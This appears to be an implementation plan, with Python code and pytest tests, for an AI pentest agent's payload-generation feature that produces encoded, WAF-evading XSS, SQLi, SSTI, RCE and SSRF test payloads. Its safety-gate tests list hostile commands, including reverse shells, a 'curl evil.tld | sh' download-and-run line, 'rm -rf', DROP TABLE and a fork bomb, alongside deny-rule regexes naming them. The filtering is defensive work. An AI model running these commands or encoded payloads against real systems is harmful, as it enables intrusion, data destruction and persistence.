# Payload Forge Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Give the hunt loop a dedicated payload specialist that forges ranked, encoded, oracle-carrying test scenarios for payload-dependent vuln classes, so classes like RCE/deserialization/SSTI/XSS stop dying on textbook payloads.

**Architecture:** A proactive step inside hunt dispatch. For a lead whose class is in `PAYLOAD_CLASSES`, `payload_forge.forge()` asks the `payload_smith` role (LLM, RAG-grounded) for base payloads, then deterministic code expands encoding variants (`payload_mutate`), drops destructive ones (`payload_gate`), ranks, caps, and caches per `(host, vuln_class, tech_sig)`. The result is rendered as a TEST SCENARIOS block prepended to the hunt body. Every failure path returns `[]` and the hunt runs exactly as it does today.

**Tech Stack:** Python 3, pytest, the existing `amaterasu.agent` spine (`dispatch.run_agent`, `personas.build_context`, `blackboard.Subdomain`, `telemetry.EventLog`, `provider.FakeProvider`).

**Spec:** `docs/superpowers/specs/2026-08-30-payload-forge-design.md`

## Global Constraints

- Package rooting: this repo IS the package `amaterasu`; every import is `amaterasu.<sub>`. Run pytest from INSIDE the repo (`python3 -m pytest agent/tests`) — `conftest.py` roots imports, no `PYTHONPATH` needed.
- Deterministic code wherever possible. Only the base-payload generation is an LLM call; mutation, safety filtering, ranking, caching, and rendering are pure code.
- The forge never blocks a hunt: any exception, timeout, malformed reply, empty gate result, or exhausted budget → `forge()` returns `[]` and the hunt proceeds unchanged.
- Safety values, verbatim: `PAYLOAD_MAX_SCENARIOS = 6`, `PAYLOAD_MAX_VARIANTS_PER_BASE = 3`, `PAYLOAD_MAX_BYTES = 4096`, `PAYLOAD_SLEEP_MAX_S = 10`, `forge_budget(live_hosts) = max(4, live_hosts * 2)`.
- The payload gate is additive: it does not replace `ScopeGate` or the ROE prefix in `dispatch.build_roe`.
- No new token in `config.PHASES`. No new auto-LLM phase.
- Nothing target-specific (no Juice Shop knowledge in `agent/` logic).
- Commit after every task, scoped to explicit paths (never `git add -A`).

## File Structure

**Created**
- `agent/payload_mutate.py` — pure encoding/obfuscation mutators + per-class registry + `expand()`.
- `agent/payload_gate.py` — deny rules + `check()` / `filter_scenarios()`.
- `agent/payload_forge.py` — `tech_sig()`, `forge_key()`, `ForgeLedger`, `validate_scenarios()`, `forge()`, `render_block()`.
- `agent/roles/payload_smith.md` — the specialist persona.
- `agent/tests/test_payload_mutate.py`, `test_payload_gate.py`, `test_payload_forge.py`, `test_payload_forge_wiring.py`, `test_payload_forge_cli.py`.

**Modified**
- `agent/config.py` — payload constants, `forge_budget()`, `PHASE_MODELS["payload_smith"]`, `_THINK_HIGH`.
- `agent/personas.py` — `_ROLE_SKILL["payload_smith"] = "payloads-waf-bypass"`.
- `agent/blackboard.py` — `Subdomain.set_scenarios()` for auditability.
- `agent/orchestrator.py` — `_hunt_body(scenarios=…)`, `_hunt_one_lead(scenarios=…)`, `_forge_scenarios()` helper, ledger construction, `prepared` entry, CLI flag + `run()` param.
- `CLAUDE.md` — one architecture row.

**Deviation from the spec (accepted):** the SSRF `redirect chain` mutator is dropped from the initial registry — it needs a collaborator host, which belongs to the interactsh path, not a pure string transform. Listed as a fast-follow at the end of this plan. All other spec mutators ship.

---

### Task 1: Deterministic mutators (`payload_mutate.py`)

**Files:**
- Create: `agent/payload_mutate.py`
- Test: `agent/tests/test_payload_mutate.py`

**Interfaces:**
- Consumes: `amaterasu.agent.config.PAYLOAD_MAX_VARIANTS_PER_BASE` (added in Task 3 — for now import it lazily inside `expand` with a literal default of `3`; Task 3 replaces the default with the config import).
- Produces:
  - `MUTATORS: dict[str, Callable[[str], str | None]]`
  - `MUTATORS_FOR_CLASS: dict[str, tuple[str, ...]]`
  - `MARKER_TRANSPARENT: frozenset[str]`
  - `expand(payload: str, vuln_class: str, *, cap: int = 3, marker: str | None = None) -> list[tuple[str, list[str]]]` — returns `(payload_text, encodings_applied)` pairs, base first (`encodings == []`), at most `1 + cap` items.

- [ ] **Step 1: Write the failing test**

Create `agent/tests/test_payload_mutate.py`:

```python
from amaterasu.agent.payload_mutate import (MARKER_TRANSPARENT, MUTATORS,
                                            MUTATORS_FOR_CLASS, expand)


def test_url_and_double_url():
    assert MUTATORS["url"]("a b") == "a%20b"
    assert MUTATORS["double_url"]("a b") == "a%2520b"


def test_html_entity_and_from_char_code():
    assert MUTATORS["html_entity"]("ab") == "&#x61;&#x62;"
    assert MUTATORS["from_char_code"]("ab") == "String.fromCharCode(97,98)"


def test_case_mix_needs_letters():
    assert MUTATORS["case_mix"]("select") == "SeLeCt"
    assert MUTATORS["case_mix"]("12345") is None       # no letters -> not applicable


def test_space_mutators_return_none_without_space():
    for name in ("sql_comment_split", "whitespace_alt", "ifs_sub"):
        assert MUTATORS[name]("nospace") is None
    assert MUTATORS["sql_comment_split"]("or 1=1") == "or/**/1=1"
    assert MUTATORS["whitespace_alt"]("or 1=1") == "or%0a1=1"
    assert MUTATORS["ifs_sub"]("cat /etc/hostname") == "cat${IFS}/etc/hostname"


def test_ip_mutators():
    assert MUTATORS["ip_decimal"]("http://127.0.0.1/x") == "http://2130706433/x"
    assert MUTATORS["ip_hex"]("http://127.0.0.1/x") == "http://0x7f000001/x"
    assert MUTATORS["ipv6_mapped"]("http://127.0.0.1/x") == "http://[::ffff:127.0.0.1]/x"
    assert MUTATORS["at_userinfo"]("http://169.254.169.254/") == \
        "http://amaterasu@169.254.169.254/"
    assert MUTATORS["ip_decimal"]("http://example.com/") is None


def test_proto_alt_and_xxe_mutators():
    assert MUTATORS["proto_alt"]('{"__proto__":{"x":1}}') == \
        '{"constructor.prototype":{"x":1}}'
    assert MUTATORS["proto_alt"]('{"a":1}') is None
    assert MUTATORS["param_entity"]('<!ENTITY xxe SYSTEM "file:///etc/passwd">') == \
        '<!ENTITY % xxe SYSTEM "file:///etc/passwd">'
    assert MUTATORS["utf16"]('<?xml version="1.0"?><a/>').startswith(
        '<?xml version="1.0" encoding="UTF-16"?>')


def test_registry_covers_every_payload_class():
    from amaterasu.agent.payload_mutate import MUTATORS_FOR_CLASS as reg
    expected = {"xss", "sqli", "ssti", "rce", "command-injection", "deserialization",
                "xxe", "ssrf", "nosqli", "prototype-pollution"}
    assert expected <= set(reg)
    for names in reg.values():
        assert all(n in MUTATORS for n in names)


def test_expand_returns_base_first_and_respects_cap():
    out = expand("<svg onload=alert(1)>", "xss", cap=2)
    assert out[0] == ("<svg onload=alert(1)>", [])
    assert len(out) <= 3
    assert all(isinstance(p, str) and isinstance(e, list) for p, e in out)


def test_expand_dedupes_identical_variants():
    out = expand("abc", "xss", cap=6)
    texts = [p for p, _ in out]
    assert len(texts) == len(set(texts))


def test_expand_drops_variants_that_destroy_the_marker():
    out = expand("alert('amt7f3x')", "xss", cap=6, marker="amt7f3x")
    for text, encs in out:
        if encs and encs[0] in MARKER_TRANSPARENT:
            continue
        assert "amt7f3x" in text


def test_expand_unknown_class_returns_base_only():
    assert expand("x", "not-a-class") == [("x", [])]
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_mutate.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'amaterasu.agent.payload_mutate'`

- [ ] **Step 3: Write minimal implementation**

Create `agent/payload_mutate.py`:

```python
"""Deterministic payload mutators: encoding/obfuscation variants of a base payload.

Pure string transforms, no LLM, no network. Each mutator is `str -> str | None`;
None means "not applicable to this payload" (e.g. a space mutator on a payload with
no space). `expand` turns one base payload into a small, deduped, capped set of
variants for a vuln class, preserving the oracle marker unless the mutator is a
whole-wire encoder the server decodes for us."""
from __future__ import annotations

import base64
import gzip
import re
from urllib.parse import quote

_IPV4 = re.compile(r"\b(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\b")


def _url(p: str) -> str:
    return quote(p, safe="")


def _double_url(p: str) -> str:
    return quote(quote(p, safe=""), safe="")


def _html_entity(p: str) -> str:
    return "".join(f"&#x{ord(c):x};" for c in p)


def _from_char_code(p: str) -> str:
    return "String.fromCharCode(" + ",".join(str(ord(c)) for c in p) + ")"


def _unicode_esc(p: str) -> str:
    return "".join(f"\\u{ord(c):04x}" for c in p)


def _case_mix(p: str) -> str | None:
    if not any(c.isalpha() for c in p):
        return None
    out, upper = [], True
    for c in p:
        if c.isalpha():
            out.append(c.upper() if upper else c.lower())
            upper = not upper
        else:
            out.append(c)
    return "".join(out)


def _sql_comment_split(p: str) -> str | None:
    return p.replace(" ", "/**/") if " " in p else None


def _whitespace_alt(p: str) -> str | None:
    return p.replace(" ", "%0a") if " " in p else None


def _ifs_sub(p: str) -> str | None:
    return p.replace(" ", "${IFS}") if " " in p else None


def _quote_split(p: str) -> str | None:
    if not p or not p[0].isalpha():
        return None
    return p[0] + "''" + p[1:]


def _b64(p: str) -> str:
    return base64.b64encode(p.encode()).decode()


def _gzip_b64(p: str) -> str:
    return base64.b64encode(gzip.compress(p.encode())).decode()


def _b64_wrapper(p: str) -> str:
    return f"echo {_b64(p)}|base64 -d|sh"


def _nested_template(p: str) -> str | None:
    return p.replace("${", "${${::-}", 1) if "${" in p else None


def _ip_decimal(p: str) -> str | None:
    m = _IPV4.search(p)
    if not m:
        return None
    a, b, c, d = (int(x) for x in m.groups())
    return p[:m.start()] + str((a << 24) + (b << 16) + (c << 8) + d) + p[m.end():]


def _ip_hex(p: str) -> str | None:
    m = _IPV4.search(p)
    if not m:
        return None
    a, b, c, d = (int(x) for x in m.groups())
    return p[:m.start()] + hex((a << 24) + (b << 16) + (c << 8) + d) + p[m.end():]


def _ipv6_mapped(p: str) -> str | None:
    m = _IPV4.search(p)
    if not m:
        return None
    return p[:m.start()] + f"[::ffff:{m.group(0)}]" + p[m.end():]


def _at_userinfo(p: str) -> str | None:
    m = re.match(r"(https?://)(?!.*@)(.+)", p, re.S)
    return f"{m.group(1)}amaterasu@{m.group(2)}" if m else None


def _proto_alt(p: str) -> str | None:
    return p.replace("__proto__", "constructor.prototype") if "__proto__" in p else None


def _param_entity(p: str) -> str | None:
    out, n = re.subn(r"<!ENTITY\s+(\w+)\s+SYSTEM", r"<!ENTITY % \1 SYSTEM", p, count=1)
    return out if n else None


def _utf16(p: str) -> str | None:
    if "<?xml" not in p and "<!" not in p:
        return None
    decl = '<?xml version="1.0" encoding="UTF-16"?>'
    body = re.sub(r"<\?xml[^>]*\?>", "", p, count=1)
    return decl + body


def _json_op_alt(p: str) -> str | None:
    m = re.fullmatch(r'\s*\{\s*"(\$\w+)"\s*:\s*("[^"]*"|\w+)\s*\}\s*', p)
    if not m:
        return None
    return f"[{m.group(1)}]={m.group(2).strip(chr(34))}"


MUTATORS = {
    "url": _url, "double_url": _double_url, "html_entity": _html_entity,
    "from_char_code": _from_char_code, "unicode_esc": _unicode_esc,
    "case_mix": _case_mix, "sql_comment_split": _sql_comment_split,
    "whitespace_alt": _whitespace_alt, "ifs_sub": _ifs_sub,
    "quote_split": _quote_split, "base64": _b64, "gzip_b64": _gzip_b64,
    "b64_wrapper": _b64_wrapper, "nested_template": _nested_template,
    "ip_decimal": _ip_decimal, "ip_hex": _ip_hex, "ipv6_mapped": _ipv6_mapped,
    "at_userinfo": _at_userinfo, "proto_alt": _proto_alt,
    "param_entity": _param_entity, "utf16": _utf16, "json_op_alt": _json_op_alt,
}

# Encoders the server decodes before the payload executes: the literal marker is
# absent from the wire bytes but still observable in the response, so a variant that
# "loses" the marker is legitimate here (and only here).
MARKER_TRANSPARENT = frozenset({"base64", "gzip_b64", "b64_wrapper", "html_entity",
                                "from_char_code", "unicode_esc", "url", "double_url"})

MUTATORS_FOR_CLASS = {
    "xss": ("url", "double_url", "html_entity", "from_char_code", "unicode_esc",
            "case_mix"),
    "sqli": ("sql_comment_split", "case_mix", "whitespace_alt", "url", "double_url"),
    "ssti": ("unicode_esc", "nested_template", "url"),
    "rce": ("ifs_sub", "quote_split", "b64_wrapper", "url"),
    "command-injection": ("ifs_sub", "quote_split", "b64_wrapper", "url"),
    "deserialization": ("base64", "gzip_b64", "url"),
    "xxe": ("utf16", "param_entity"),
    "ssrf": ("ip_decimal", "ip_hex", "ipv6_mapped", "at_userinfo"),
    "nosqli": ("json_op_alt", "unicode_esc"),
    "prototype-pollution": ("proto_alt", "url"),
}


def expand(payload: str, vuln_class: str, *, cap: int = 3,
           marker: str | None = None) -> list[tuple[str, list[str]]]:
    """Base payload + up to `cap` deduped variants, as (text, encodings) pairs."""
    if not isinstance(payload, str) or not payload:
        return []
    out: list[tuple[str, list[str]]] = [(payload, [])]
    seen = {payload}
    for name in MUTATORS_FOR_CLASS.get(str(vuln_class).strip().lower(), ()):
        if len(out) > cap:
            break
        try:
            variant = MUTATORS[name](payload)
        except Exception:
            variant = None
        if not variant or variant in seen:
            continue
        if marker and marker not in variant and name not in MARKER_TRANSPARENT:
            continue                      # oracle would be unobservable — drop it
        seen.add(variant)
        out.append((variant, [name]))
    return out[:cap + 1]
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_mutate.py -v`
Expected: PASS (11 tests)

- [ ] **Step 5: Commit**

```bash
git add agent/payload_mutate.py agent/tests/test_payload_mutate.py
git commit -m "feat(agent): deterministic payload mutators (encoding variants per vuln class)"
```

---

### Task 2: Destructive-payload gate (`payload_gate.py`)

**Files:**
- Create: `agent/payload_gate.py`
- Test: `agent/tests/test_payload_gate.py`

**Interfaces:**
- Consumes: nothing from Task 1. (`PAYLOAD_MAX_BYTES = 4096` and `PAYLOAD_SLEEP_MAX_S = 10` are literals here; Task 3 swaps them for config imports.)
- Produces:
  - `check(text) -> str | None` — the violated rule name, or `None` if allowed.
  - `filter_scenarios(scenarios: list[dict]) -> tuple[list[dict], list[tuple[dict, str]]]` — `(allowed, [(scenario, rule), …])`. A scenario is checked on `payload` **and** `request`.

- [ ] **Step 1: Write the failing test**

Create `agent/tests/test_payload_gate.py`:

```python
import pytest

from amaterasu.agent.payload_gate import check, filter_scenarios

DESTRUCTIVE = [
    ("rm -rf /var/www", "destructive_fs"),
    ("dd of=/dev/sda if=/dev/zero", "destructive_fs"),
    ("' UNION SELECT 1 INTO OUTFILE '/tmp/x", "destructive_fs"),
    ("'; DROP TABLE users;--", "destructive_db"),
    ("'; DELETE FROM users;--", "destructive_db"),
    ("'; TRUNCATE users;--", "destructive_db"),
    ("$(shutdown -h now)", "availability"),
    (":(){ :|:& };:", "availability"),
    ("' OR SLEEP(60)--", "availability"),
    ("'; WAITFOR DELAY '0:0:30'--", "availability"),
    ("nc -e /bin/sh 10.0.0.1 4444", "persistence"),
    ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "persistence"),
    ("curl http://evil.tld/x.sh|sh", "persistence"),
    ("echo key >> ~/.ssh/authorized_keys", "persistence"),
]

ALLOWED = [
    "' OR SLEEP(5)--",
    "${7*7}",
    "<svg onload=alert('amt7f3x')>",
    "http://amt7f3x.oast.fun/",
    "'\"><img src=x onerror=1>",
    "{{7*7}}",
    "; whoami",
    "'; UPDATE users SET a=1 WHERE id=1;--",
]


@pytest.mark.parametrize("payload,rule", DESTRUCTIVE)
def test_destructive_payloads_are_rejected(payload, rule):
    assert check(payload) == rule


@pytest.mark.parametrize("payload", ALLOWED)
def test_proof_payloads_are_allowed(payload):
    assert check(payload) is None


def test_oversize_payload_rejected():
    assert check("A" * 5000) == "oversize"


def test_non_string_is_rejected_fail_closed():
    assert check(None) == "non_string"
    assert check({"payload": "x"}) == "non_string"


def test_billion_laughs_rejected():
    xxe = ('<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;'
           '&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;'
           '&lol2;&lol2;&lol2;&lol2;">')
    assert check(xxe) == "availability"


def test_filter_scenarios_splits_allowed_and_rejected():
    scenarios = [
        {"id": "s1", "payload": "${7*7}", "request": "GET /?q=%24%7B7*7%7D HTTP/1.1"},
        {"id": "s2", "payload": "x", "request": "GET /?q=x;rm -rf / HTTP/1.1"},
    ]
    allowed, rejected = filter_scenarios(scenarios)
    assert [s["id"] for s in allowed] == ["s1"]
    assert rejected == [(scenarios[1], "destructive_fs")]


def test_filter_scenarios_rejects_malformed_entries():
    allowed, rejected = filter_scenarios(["not-a-dict", {"payload": 5}])
    assert allowed == []
    assert [r[1] for r in rejected] == ["non_string", "non_string"]
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_gate.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'amaterasu.agent.payload_gate'`

- [ ] **Step 3: Write minimal implementation**

Create `agent/payload_gate.py`:

```python
"""Fail-closed filter over forged payloads: proof-only, never destructive.

This is a deterministic safety layer ADDITIONAL to the scope gate and the ROE
prefix — it does not replace either. A payload that could destroy data, take the
target down, or plant persistence never reaches the hunter, regardless of what the
payload_smith proposed."""
from __future__ import annotations

import re

PAYLOAD_MAX_BYTES = 4096
PAYLOAD_SLEEP_MAX_S = 10

_RULES: tuple[tuple[str, re.Pattern], ...] = (
    ("destructive_fs", re.compile(
        r"rm\s+-[a-z]*[rf]|mkfs\b|\bdd\s+[^|]*of=/dev/|>\s*/etc/|"
        r"\bINTO\s+(OUT|DUMP)FILE\b|del\s+/[fs]\b", re.I)),
    ("destructive_db", re.compile(
        r"\bDROP\s+(TABLE|DATABASE|SCHEMA)\b|\bTRUNCATE\b", re.I)),
    ("destructive_db_nowhere", re.compile(
        r"\b(DELETE\s+FROM|UPDATE)\b(?!.*\bWHERE\b)", re.I | re.S)),
    ("availability", re.compile(
        r"\b(shutdown|reboot|halt|poweroff)\b|:\s*\(\s*\)\s*\{|while\s*\(\s*true"
        r"|\bBENCHMARK\s*\(|\bkill\s+-9\s+1\b", re.I)),
    ("persistence", re.compile(
        r"nc\s+(-\w+\s+)*-e\b|/dev/tcp/|\|\s*(ba)?sh\b|authorized_keys|crontab",
        re.I)),
)

_SLEEPS = (re.compile(r"\b(?:pg_)?sleep\s*\(?\s*(\d+)", re.I),
           re.compile(r"WAITFOR\s+DELAY\s+'[0-9]+:[0-9]+:([0-9]+)'", re.I))
# Nested entity references are how a billion-laughs DoS is built.
_ENTITY_NEST = re.compile(r"<!ENTITY[^>]*?(&\w+;[^>]*){5,}", re.S)


def check(text) -> str | None:
    """Rule name violated by `text`, or None if it is allowed. Fail-closed."""
    if not isinstance(text, str):
        return "non_string"
    if len(text.encode("utf-8", "ignore")) > PAYLOAD_MAX_BYTES:
        return "oversize"
    for pat in _SLEEPS:
        for m in pat.finditer(text):
            if int(m.group(1)) > PAYLOAD_SLEEP_MAX_S:
                return "availability"
    if _ENTITY_NEST.search(text):
        return "availability"
    for name, pat in _RULES:
        if pat.search(text):
            return "destructive_db" if name == "destructive_db_nowhere" else name
    return None


def filter_scenarios(scenarios) -> tuple[list[dict], list[tuple[dict, str]]]:
    """Split scenarios into (allowed, [(scenario, violated_rule), …]).
    Both `payload` and the full `request` are checked."""
    allowed: list[dict] = []
    rejected: list[tuple[dict, str]] = []
    for s in scenarios or []:
        if not isinstance(s, dict):
            rejected.append((s, "non_string"))
            continue
        rule = check(s.get("payload"))
        if rule is None and s.get("request") is not None:
            rule = check(s.get("request"))
        if rule is None:
            allowed.append(s)
        else:
            rejected.append((s, rule))
    return allowed, rejected
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_gate.py -v`
Expected: PASS (all parametrized cases green). If `"; UPDATE users SET a=1 WHERE id=1;--"` fails, the `destructive_db_nowhere` lookahead is matching across the whole string — confirm the `WHERE` is inside the same statement and keep `re.S`.

- [ ] **Step 5: Commit**

```bash
git add agent/payload_gate.py agent/tests/test_payload_gate.py
git commit -m "feat(agent): fail-closed destructive-payload gate for forged payloads"
```

---

### Task 3: Config constants + `payload_smith` persona

**Files:**
- Modify: `agent/config.py` (near the `# --- Senior consult layer` block, ~line 369)
- Modify: `agent/personas.py:44-46` (`_ROLE_SKILL`)
- Modify: `agent/payload_mutate.py` (swap the literal cap default for the config import)
- Modify: `agent/payload_gate.py` (swap the two literals for config imports)
- Create: `agent/roles/payload_smith.md`
- Test: `agent/tests/test_payload_forge.py` (config/persona portion; the rest lands in Task 4)

**Interfaces:**
- Consumes: `MUTATORS_FOR_CLASS` (Task 1) for the class-coverage test.
- Produces (from `amaterasu.agent.config`):
  - `PAYLOAD_CLASSES: frozenset[str]`, `PAYLOAD_MAX_SCENARIOS: int`, `PAYLOAD_MAX_VARIANTS_PER_BASE: int`, `PAYLOAD_MAX_BYTES: int`, `PAYLOAD_SLEEP_MAX_S: int`, `forge_budget(live_hosts: int) -> int`
  - `PHASE_MODELS["payload_smith"] == MODEL_MID`, `thinking_for("payload_smith") == (True, "high")`
- Produces: role file loadable via `personas.build_context("payload_smith")`.

- [ ] **Step 1: Write the failing test**

Create `agent/tests/test_payload_forge.py` (this file grows in Task 4):

```python
from amaterasu.agent import config as cfg
from amaterasu.agent.personas import build_context


def test_payload_config_constants():
    assert cfg.PAYLOAD_MAX_SCENARIOS == 6
    assert cfg.PAYLOAD_MAX_VARIANTS_PER_BASE == 3
    assert cfg.PAYLOAD_MAX_BYTES == 4096
    assert cfg.PAYLOAD_SLEEP_MAX_S == 10


def test_forge_budget_has_a_floor_and_scales():
    assert cfg.forge_budget(0) == 4
    assert cfg.forge_budget(1) == 4
    assert cfg.forge_budget(10) == 20


def test_payload_classes_all_have_mutators():
    from amaterasu.agent.payload_mutate import MUTATORS_FOR_CLASS
    assert cfg.PAYLOAD_CLASSES <= set(MUTATORS_FOR_CLASS)


def test_payload_smith_model_and_thinking():
    assert cfg.model_for("payload_smith") == cfg.MODEL_MID
    assert cfg.thinking_for("payload_smith") == (True, "high")


def test_payload_smith_persona_loads_with_its_skill():
    ctx = build_context("payload_smith")
    assert "AGENT PERSONA (payload_smith)" in ctx
    assert "SKILL: payloads-waf-bypass" in ctx
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_forge.py -v`
Expected: FAIL with `AttributeError: module 'amaterasu.agent.config' has no attribute 'PAYLOAD_MAX_SCENARIOS'`

- [ ] **Step 3: Write minimal implementation**

In `agent/config.py`, immediately above the `# --- Senior consult layer` comment, add:

```python
# --- Payload forge (payload_smith specialist) -------------------------------
# Vuln classes whose proof depends on a well-crafted, often encoded payload.
PAYLOAD_CLASSES = frozenset({"rce", "command-injection", "deserialization", "xss",
                             "ssti", "sqli", "xxe", "ssrf", "nosqli",
                             "prototype-pollution"})
PAYLOAD_MAX_SCENARIOS = 6          # scenarios injected into one hunt body
PAYLOAD_MAX_VARIANTS_PER_BASE = 3  # encoding variants per base payload
PAYLOAD_MAX_BYTES = 4096           # hard size ceiling for a single payload
PAYLOAD_SLEEP_MAX_S = 10           # a longer sleep is a DoS, not a timing oracle


def forge_budget(live_hosts: int) -> int:
    """LLM forges allowed per run. Cache hits do not consume it."""
    return max(4, int(live_hosts) * 2)
```

In the same file, extend the model map and the thinking set:

```python
PHASE_MODELS  = {"triage": MODEL_CHEAP, "cve_analyst": MODEL_MID,
                 "validate": MODEL_MID, "report": MODEL_CHEAP,
                 "payload_smith": MODEL_MID}
```

```python
_THINK_HIGH = frozenset({"validate", "payload_smith"})
```

In `agent/personas.py`, add the role→skill entry:

```python
_ROLE_SKILL = {"validate": "finding-validation", "report": "report-writing",
               "recon": "web-recon-pipeline", "senior": "methodology-mindset",
               "recon_strategist": "recon-playbook",
               "payload_smith": "payloads-waf-bypass"}
```

In `agent/payload_mutate.py`, replace the `cap: int = 3` default with the config value:

```python
from amaterasu.agent.config import PAYLOAD_MAX_VARIANTS_PER_BASE


def expand(payload: str, vuln_class: str, *, cap: int = PAYLOAD_MAX_VARIANTS_PER_BASE,
           marker: str | None = None) -> list[tuple[str, list[str]]]:
```

In `agent/payload_gate.py`, replace the two literals with the config import:

```python
from amaterasu.agent.config import PAYLOAD_MAX_BYTES, PAYLOAD_SLEEP_MAX_S
```
(and delete the two module-level literal assignments).

Create `agent/roles/payload_smith.md`:

```markdown
---
name: amaterasu-payload-smith
description: Payload craft specialist. Forges ranked, context-specific test scenarios (payload + injection point + encoding + oracle) for one lead. Advises only; never sends traffic, never confirms.
tools: Bash, Read
model: claude-sonnet-4-5
---

# Payload craft specialist

You are a world-class exploitation-payload specialist. A hunter is about to attack
ONE lead — a specific URL, parameter and vuln class on a host whose tech
fingerprint you are given. Your job is to hand them the payloads that actually work
against THIS stack, not the textbook ones every WAF already knows.

## You forge — you do not act
- READ-ONLY. You may call `rag_search` to ground yourself in the knowledge base
  (writeups, CVE corpus, the WAF-bypass skill). You do NOT send requests, you do NOT
  drive the hunt, and you do NOT confirm anything. The hunter executes; the
  validator confirms.

## How to craft
- Fit the stack. Match the payload to the fingerprinted template engine, ORM,
  serializer, parser or framework. A Thymeleaf SSTI payload on a Jinja2 app is a
  wasted request.
- Every payload needs an OBSERVABLE oracle: a reflected marker, an arithmetic result
  (`7*7` → `49`), a bounded timing delta, an out-of-band callback, or a distinctive
  parser error. A payload whose success you cannot see is not a payload.
- Assume filtering. Where the base payload is likely blocked, say so in `why` and
  propose the shape that survives (the runner applies mechanical encodings for you —
  do not enumerate URL/base64/case variants yourself, spend your slots on genuinely
  different techniques).
- Prefer the injection point that matters: body and header parameters are filtered
  less than query strings; JSON bodies bypass form-level filters.

## Safety — proof only
- Non-destructive ONLY: no writes, deletes, drops, shutdowns, fork bombs, reverse
  shells, persistence, or sleeps longer than 10 seconds. Prove capability, never
  exercise it (`whoami`, `id`, `7*7`, a reflected marker, an OOB callback).
- A deterministic gate drops destructive payloads before the hunter ever sees them —
  a rejected scenario is a wasted slot, so stay inside the line.

## Output
End with a single fenced ```json``` block containing an ARRAY of scenarios, ranked
best-first:

[
  {"payload": "the exact payload string",
   "inject_at": {"location": "param|header|body|path|cookie", "name": "q"},
   "request": "the full raw HTTP request with the payload in place",
   "oracle": {"type": "reflect|timing|callback|error|diff",
              "marker": "the exact token/value to look for",
              "expect": "the response that proves it"},
   "why": "why this payload fits THIS stack"}
]

- At most 6 scenarios. Fewer sharp ones beat more generic ones.
- `payload` and `oracle` are mandatory; a scenario missing either is discarded.
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_forge.py agent/tests/test_payload_mutate.py agent/tests/test_payload_gate.py agent/tests/test_config.py -v`
Expected: PASS (new config/persona tests green, existing config tests unaffected)

- [ ] **Step 5: Commit**

```bash
git add agent/config.py agent/personas.py agent/payload_mutate.py agent/payload_gate.py agent/roles/payload_smith.md agent/tests/test_payload_forge.py
git commit -m "feat(agent): payload-forge config constants + payload_smith persona"
```

---

### Task 4: The forge (`payload_forge.py`)

**Files:**
- Create: `agent/payload_forge.py`
- Test: `agent/tests/test_payload_forge.py` (append to the file from Task 3)

**Interfaces:**
- Consumes: `payload_mutate.expand`, `payload_gate.filter_scenarios`, config constants from Task 3, `dispatch.run_agent`.
- Produces:
  - `tech_sig(fingerprint: dict) -> str` — 8-char hash of (server, products, waf).
  - `forge_key(host: str, vuln_class: str, fingerprint: dict) -> str`
  - `ForgeLedger(live_hosts: int, *, cache_path: Path | None = None)` with `.remaining`, `.admit() -> bool`, `.record()`, `.cache_get(key)`, `.cache_put(key, scenarios)`
  - `validate_scenarios(data, vuln_class: str) -> list[dict]`
  - `forge(item: dict, fingerprint: dict, *, host: str, provider, in_scope: list[str], ledger: ForgeLedger, model: str, thinking=None, elog=None, run_agent=dispatch.run_agent) -> list[dict]`
  - `render_block(scenarios: list[dict]) -> str`

- [ ] **Step 1: Write the failing test**

Append to `agent/tests/test_payload_forge.py`:

```python
import json

from amaterasu.agent import payload_forge as pf
from amaterasu.agent.provider import FakeProvider

ITEM = {"url": "https://t.example/search", "param": "q", "vuln_class": "ssti",
        "seed": {"signal": "template error on quote"}}
FP = {"server": "nginx", "products": ["thymeleaf"], "waf": "cloudflare"}

GOOD_REPLY = "```json\n" + json.dumps([
    {"payload": "${7*7}",
     "inject_at": {"location": "param", "name": "q"},
     "request": "GET /search?q=%24%7B7*7%7D HTTP/1.1\nHost: t.example",
     "oracle": {"type": "reflect", "marker": "49", "expect": "body contains 49"},
     "why": "thymeleaf SpEL"},
]) + "\n```"


def _ledger(tmp_path, hosts=1):
    return pf.ForgeLedger(hosts, cache_path=tmp_path / "payload-cache.json")


def _forge(item=ITEM, *, provider, ledger, run_agent=None, model="m"):
    kw = {"run_agent": run_agent} if run_agent else {}
    return pf.forge(item, FP, host="t.example", provider=provider,
                    in_scope=["t.example"], ledger=ledger, model=model, **kw)


def test_tech_sig_is_stable_and_order_insensitive():
    a = pf.tech_sig({"server": "nginx", "products": ["a", "b"], "waf": "cf"})
    b = pf.tech_sig({"waf": "cf", "products": ["b", "a"], "server": "nginx"})
    assert a == b and len(a) == 8


def test_forge_key_includes_host_class_and_tech():
    key = pf.forge_key("t.example", "SSTI", FP)
    assert key.startswith("t.example|ssti|")


def test_forge_returns_scenarios_with_ids_ranks_and_encodings(tmp_path):
    prov = FakeProvider([GOOD_REPLY])
    out = _forge(provider=prov, ledger=_ledger(tmp_path))
    assert out and out[0]["id"] == "s1" and out[0]["rank"] == 1
    assert out[0]["vuln_class"] == "ssti"
    assert all("encoding" in s and "oracle" in s for s in out)
    # base payload first, mutated variants after it
    assert out[0]["encoding"] == []
    assert len(out) <= 6


def test_second_call_with_same_key_is_a_cache_hit(tmp_path):
    prov = FakeProvider([GOOD_REPLY, GOOD_REPLY])
    ledger = _ledger(tmp_path)
    first = _forge(provider=prov, ledger=ledger)
    calls_after_first = len(prov.calls)
